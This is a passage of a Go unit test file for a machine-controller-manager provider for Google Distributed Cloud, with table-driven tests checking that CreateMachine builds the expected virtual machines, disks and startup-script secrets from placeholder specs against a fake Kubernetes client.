// Copyright 2025 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package provider

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"maps"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/gardener/machine-controller-manager/pkg/apis/machine/v1alpha1"
	"github.com/gardener/machine-controller-manager/pkg/util/provider/driver"
	"github.com/gardener/machine-controller-manager/pkg/util/provider/machinecodes/codes"
	"github.com/gardener/machine-controller-manager/pkg/util/provider/machinecodes/status"
	"github.com/google/go-cmp/cmp"
	"github.com/google/go-cmp/cmp/cmpopts"
	networkingv1 "github.com/googlecloudplatform/google-distributed-cloud-apis/pkg/apis/public/networking/v1"
	vmv1 "github.com/googlecloudplatform/google-distributed-cloud-apis/pkg/apis/public/virtualmachine/v1"
	corev1 "k8s.io/api/core/v1"
	apierrors "k8s.io/apimachinery/pkg/api/errors"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apimachinery/pkg/runtime/serializer"
	"k8s.io/apimachinery/pkg/types"
	"k8s.io/apimachinery/pkg/util/wait"
	k8stesting "k8s.io/client-go/testing"
	"k8s.io/utils/ptr"
	"sigs.k8s.io/controller-runtime/pkg/client"
	k8sfake "sigs.k8s.io/controller-runtime/pkg/client/fake"
	"sigs.k8s.io/controller-runtime/pkg/client/interceptor"

	api "github.com/gardener/machine-controller-manager-provider-gdc/pkg/provider/apis"
	"github.com/gardener/machine-controller-manager-provider-gdc/pkg/spi"
	mock "github.com/gardener/machine-controller-manager-provider-gdc/pkg/spi/fake"
)

func scheme() *runtime.Scheme {
	s := runtime.NewScheme()
	_ = vmv1.AddToScheme(s)
	_ = corev1.AddToScheme(s)
	return s
}

func TestProvider_CreateMachine(t *testing.T) {
	type args struct {
		ctx context.Context
		req *driver.CreateMachineRequest
	}
	tests := []struct {
		name         string
		initObjs     []client.Object
		spiError     error
		args         args
		want         *driver.CreateMachineResponse
		wantVM       *vmv1.VirtualMachine
		wantBootDisk *vmv1.VirtualMachineDisk
		wantSecret   *corev1.Secret
	}{
		{
			name: "create VM with private registry, a performance boot disks, and a blank disk",
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{{
										Image:      "fake-image",
										Project:    "vm-system",
										Boot:       true,
										AutoDelete: true,
										SizeGB:     100,
										Type:       "Performance",
									}, {
										Boot:       false,
										AutoDelete: false,
										SizeGB:     100,
									}},
									RegistryURL:  "10.200.9.2:10443",
									CAData:       "ZmFrZS1jZXJ0",
									EnableEgress: nil,
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			initObjs: []client.Object{},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Generation:      0,
					Labels: map[string]string{
						networkingv1.EnableEgressNATLabelKey: "true",
					},
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}, {
						Boot:       ptr.To(false),
						AutoDelete: ptr.To(false),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-disk",
						},
					}},
					Compute: vmv1.Compute{
						VirtualMachineType: "fake-vm-type",
					},
					StartupScripts: []vmv1.StartupScript{
						{Name: "caInit", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-cainit-script"}},
						{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}},
					},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantBootDisk: &vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-boot-disk",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						{
							APIVersion: "virtualmachine.gdc.goog/v1",
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Spec: vmv1.VirtualMachineDiskSpec{
					Source: &vmv1.DiskSource{
						Image: &vmv1.ImageDiskSource{
							Name:      "fake-image",
							Namespace: "vm-system",
						},
					},
					Type: "Performance",
					Size: resource.MustParse("100Gi"),
				},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						metav1.OwnerReference{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with VM type",
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{
										{
											Image:      "fake-image",
											Project:    "vm-system",
											Boot:       true,
											AutoDelete: true,
											SizeGB:     100,
										},
									},
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			initObjs: []client.Object{},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels: map[string]string{
						networkingv1.EnableEgressNATLabelKey: "true",
					},
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}},
					Compute:        vmv1.Compute{VirtualMachineType: "fake-vm-type"},
					StartupScripts: []vmv1.StartupScript{{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}}},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						metav1.OwnerReference{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with existing init script",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			}},
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{
										{
											Image:      "fake-image",
											Project:    "vm-system",
											Boot:       true,
											AutoDelete: true,
											SizeGB:     100,
										},
									},
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels: map[string]string{
						networkingv1.EnableEgressNATLabelKey: "true",
					},
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}},
					Compute:        vmv1.Compute{VirtualMachineType: "fake-vm-type"},
					StartupScripts: []vmv1.StartupScript{{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}}},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						metav1.OwnerReference{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with existing disk",
			initObjs: []client.Object{&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "fake-machine-1-boot-disk",
					Namespace: "fake-shoot-project",
				},
				Spec: vmv1.VirtualMachineDiskSpec{
					Source: &vmv1.DiskSource{
						Image: &vmv1.ImageDiskSource{
							Name:      "fake-image",
							Namespace: "vm-system",
						},
					},
					Size: resource.MustParse("100Gi"),
				},
			}},
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{
										{
											Image:      "fake-image",
											Project:    "vm-system",
											Boot:       true,
											AutoDelete: true,
											SizeGB:     100,
										},
									},
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels: map[string]string{
						networkingv1.EnableEgressNATLabelKey: "true",
					},
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}},
					Compute:        vmv1.Compute{VirtualMachineType: "fake-vm-type"},
					StartupScripts: []vmv1.StartupScript{{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}}},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						metav1.OwnerReference{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with EnableEgress=true",
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{
										{
											Image:      "fake-image",
											Project:    "vm-system",
											Boot:       true,
											AutoDelete: true,
											SizeGB:     100,
										},
									},
									EnableEgress: ptr.To(true),
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			initObjs: []client.Object{},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels:          nil,
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}},
					Compute:        vmv1.Compute{VirtualMachineType: "fake-vm-type"},
					StartupScripts: []vmv1.StartupScript{{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}}},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with EnableEgress=false",
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{
										{
											Image:      "fake-image",
											Project:    "vm-system",
											Boot:       true,
											AutoDelete: true,
											SizeGB:     100,
										},
									},
									EnableEgress: ptr.To(false),
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			initObjs: []client.Object{},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels:          nil,
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}},
					Compute:        vmv1.Compute{VirtualMachineType: "fake-vm-type"},
					StartupScripts: []vmv1.StartupScript{{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}}},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := scheme()
			tracker := k8stesting.NewObjectTracker(s, serializer.NewCodecFactory(s).UniversalDecoder())
			spi := &mock.FakeSPI{
				KubeClient: k8sfake.NewClientBuilder().
					WithScheme(s).
					WithObjectTracker(tracker).
					WithObjects(tt.initObjs...).
					Build(),

				Err: tt.spiError,
			}

			p := &Provider{SPI: spi}

			got, err := p.CreateMachine(tt.args.ctx, tt.args.req)
			if err != nil {
				t.Fatalf("Provider.CreateMachine() has unexpected error = %v", err)
			}
			if !reflect.DeepEqual(got, tt.want) {
				t.Errorf("Provider.CreateMachine() = %v, want %v", got, tt.want)
			}
			if tt.wantVM != nil {
				gotVM := &vmv1.VirtualMachine{}
				if err = spi.KubeClient.Get(context.TODO(), types.NamespacedName{
					Namespace: tt.wantVM.Namespace,
					Name:      tt.wantVM.Name,
				}, gotVM); err != nil {
					t.Errorf("failed to get VM error = %v", err)
				}
				if !reflect.DeepEqual(gotVM, tt.wantVM) {
					t.Errorf("VM = %v, want %v", gotVM, tt.wantVM)
				}
			}
			if tt.wantSecret != nil {
				gotSecret := &corev1.Secret{}
				if err = spi.KubeClient.Get(context.TODO(), types.NamespacedName{
					Namespace: tt.wantSecret.Namespace,
					Name:      tt.wantSecret.Name,
				}, gotSecret); err != nil {
					t.Errorf("failed to get Secret error = %v", err)
				}
				if !reflect.DeepEqual(gotSecret, tt.wantSecret) {
					t.Errorf("Secret = %v, want %v", gotSecret, tt.wantSecret)
				}
			}
			if tt.wantBootDisk != nil {
				gotDisk := &vmv1.VirtualMachineDisk{}
				if err = spi.KubeClient.Get(context.TODO(), types.NamespacedName{
					Namespace: tt.wantBootDisk.Namespace,
					Name:      tt.wantBootDisk.Name,
				}, gotDisk); err != nil {
					t.Errorf("failed to get gdisk error = %v", err)
				}
				if diff := cmp.Diff(gotDisk, tt.wantBootDisk, cmpopts.IgnoreUnexported(vmv1.VirtualMachineDiskSpec{})); diff != "" {
					t.Errorf("gdisk(%q) returned unexpected diff (-want +got):\n%s", tt.wantBootDisk.Name, diff)
				}
			}
		})
	}
}

func TestProvider_CreateMachine_WithRegistry(t *testing.T) {
	type args struct {
		ctx context.Context
		req *driver.CreateMachineRequest
	}
	tests := []struct {
		name       string
		initObjs   []client.Object
		spiError   error
		args       args
		want       *driver.CreateMachineResponse
		wantVM     *vmv1.VirtualMachine
		wantSecret *corev1.Secret
	}{
		{
			name: "create VM with private registry, a boot disks, and a blank disk",
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{{
										Image:      "fake-image",
										Project:    "vm-system",
										Boot:       true,
										AutoDelete: true,
										SizeGB:     100,
									}, {
										Boot:       false,
										AutoDelete: false,
										SizeGB:     100,
									}},
									OrgClusterURL: "org-cluster-url",
									RegistryURL:   "10.200.9.2:10443",
									CAData:        "ZmFrZS1jZXJ0",
									SubnetName:    "test-subnet",
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Generation:      0,
					Labels: map[string]string{
						networkingv1.EnableEgressNATLabelKey: "true",
					},
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}, {
						Boot:       ptr.To(false),
						AutoDelete: ptr.To(false),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-disk",
						},
					}},
					Compute: vmv1.Compute{
						VirtualMachineType: "fake-vm-type",
					},
					StartupScripts: []vmv1.StartupScript{
						{Name: "caInit", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-cainit-script"}},
						{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}},
					},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "test-subnet",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						metav1.OwnerReference{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with VM type",
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{{
										Image:      "fake-image",
										Project:    "vm-system",
										Boot:       true,
										AutoDelete: true,
										SizeGB:     100,
									}},
									SubnetName: "test-subnet",
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels: map[string]string{
						networkingv1.EnableEgressNATLabelKey: "true",
					},
				},
				Spec: vmv1.VirtualMachineSpec{
					Disks: []vmv1.DiskAttachment{{
						Boot:       ptr.To(true),
						AutoDelete: ptr.To(true),
						VirtualMachineDiskRef: corev1.LocalObjectReference{
							Name: "fake-machine-1-boot-disk",
						},
					}},
					Compute:        vmv1.Compute{VirtualMachineType: "fake-vm-type"},
					StartupScripts: []vmv1.StartupScript{{Name: "userData", ScriptSecretRef: &corev1.LocalObjectReference{Name: "fake-machine-1-init-script"}}},
					GuestEnvironment: &vmv1.GuestEnvironment{
						AccessManagement: &vmv1.AccessManagementConfig{},
					},
					Network: &vmv1.NetworkSpec{
						Interfaces: []vmv1.NetworkInterfaceSpec{
							{
								Network: "default",
								Subnet:  "test-subnet",
							},
						},
					},
				},
				Status: vmv1.VirtualMachineStatus{},
			},
			wantSecret: &corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "2",
					OwnerReferences: []metav1.OwnerReference{
						metav1.OwnerReference{
							APIVersion: vmv1.SchemeGroupVersion.String(),
							Kind:       "VirtualMachine",
							Name:       "fake-machine-1",
						},
					},
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			},
		},
		{
			name: "create VM with existing init script",
			initObjs: []client.Object{&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1-init-script",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
				},
				Data: map[string][]byte{
					"script": []byte(`fake-bootstrap-content`),
				},
			}},
			args: args{
				ctx: nil,
				req: &driver.CreateMachineRequest{
					Machine: &v1alpha1.Machine{
						ObjectMeta: metav1.ObjectMeta{
							Name: "fake-machine-1",
						},
					},
					MachineClass: &v1alpha1.MachineClass{
						ProviderSpec: runtime.RawExtension{
							Raw: func() []byte {
								spec := api.ProviderSpec{
									Project:                 "fake-shoot-project",
									MachineType:             "fake-vm-type",
									VMRunningTimeoutSeconds: ptr.To(0),
									AccessEnabled:           false,
									Disks: []*api.Disk{{
										Image:      "fake-image",
										Project:    "vm-system",
										Boot:       true,
										AutoDelete: true,
										SizeGB:     100,
									}},
									SubnetName: "test-subnet",
								}
								raw, _ := json.Marshal(spec)
								return raw
							}(),
						},
					},
					Secret: &corev1.Secret{
						ObjectMeta: metav1.ObjectMeta{
							Name: "mcm-secret",
						},
						Data: map[string][]byte{"userData": []byte(`fake-bootstrap-content`)},
					},
				},
			},
			want: &driver.CreateMachineResponse{
				ProviderID:     "fake-machine-1",
				NodeName:       "fake-machine-1",
				LastKnownState: "Created fake-machine-1",
			},
			wantVM: &vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:            "fake-machine-1",
					Namespace:       "fake-shoot-project",
					ResourceVersion: "1",
					Labels: map[string]string{
